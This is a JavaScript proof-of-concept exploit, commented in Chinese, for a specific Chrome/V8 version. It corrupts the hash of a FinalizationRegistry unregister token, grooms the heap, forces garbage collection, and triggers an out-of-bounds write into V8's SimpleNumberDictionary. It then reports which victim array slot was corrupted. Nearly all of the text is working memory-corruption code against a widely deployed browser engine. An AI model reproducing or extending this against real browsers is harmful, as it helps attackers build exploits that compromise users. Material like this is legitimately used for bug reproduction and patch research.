// monotint PoC：触发越界 SimpleNumberDictionary
// chrome 139.0.7258.128 / v8 13.9.205.19，--no-sandbox --js-flags="--allow-natives-syntax"
var buf = new ArrayBuffer(8);
var f64 = new Float64Array(buf);
var u32 = new Uint32Array(buf);

function lh_u32_to_f64(l, h) { u32[0] = l; u32[1] = h; return f64[0]; }
function f64_to_u32l(v) { f64[0] = v; return u32[0]; }
function f64_to_u32h(v) { f64[0] = v; return u32[1]; }

function major_gc() {
    let x = [];
    x.push(new ArrayBuffer(1e9));
    x.push(new ArrayBuffer(1e9));
    x = null;
}

function build_kv(key, value) { return lh_u32_to_f64(key << 1, value); }

const undefined_value = 0x11;

let registry = new FinalizationRegistry(() => {});
let target = {};
let unregister_token = {};

// 1) 注册：让 unregister_token 拿到 hash
registry.register(target, undefined, unregister_token);

// 2) 用 Object.assign 快路径破坏 token 的 hash（修改①）
Object.assign(unregister_token, {});
Object.assign(unregister_token, {});

// 3) victim_arr 占位
let victim_arr = [];
for (let i = 0; i < 0x1000; i++) victim_arr[i] = build_kv(0x11, 0x11);

// 4) 生成 10000 个带 hash 的对象
let arr_with_hash_object = [];
{
    let weak_map = new WeakMap();
    for (let i = 0; i < 10000; i++) {
        arr_with_hash_object[i] = {};
        weak_map.set(arr_with_hash_object[i], 0);
    }
}

// 5) 触发
target = null;
major_gc();

// 6) unregister -> entry = -1 -> ClearEntry(-1) -> SetEntry(-1, the_hole, the_hole)
//    EntryToIndex(-1) = -1*2 + 3 = 1  => 把 key_map 的 Elements/Deleted/Capacity 写坏
for (let i = 0; i < arr_with_hash_object.length; i++) {
    registry.unregister(arr_with_hash_object[i]);
}

// 7) 检查越界：正常 victim_arr 应全是 build_kv(0x11,0x11)
let bad = -1;
for (let i = 0; i < victim_arr.length; i++) {
    if (victim_arr[i] !== build_kv(0x11, 0x11)) { bad = i; break; }
}
console.log("[*] corrupted victim idx =", bad);
console.log("[*] l/h of that slot =", f64_to_u32l(victim_arr[bad] || 0).toString(16),
            f64_to_u32h(victim_arr[bad] || 0).toString(16));
// 期望看到 deleted_elements / capacity 被写成 0x7d9（the_hole）
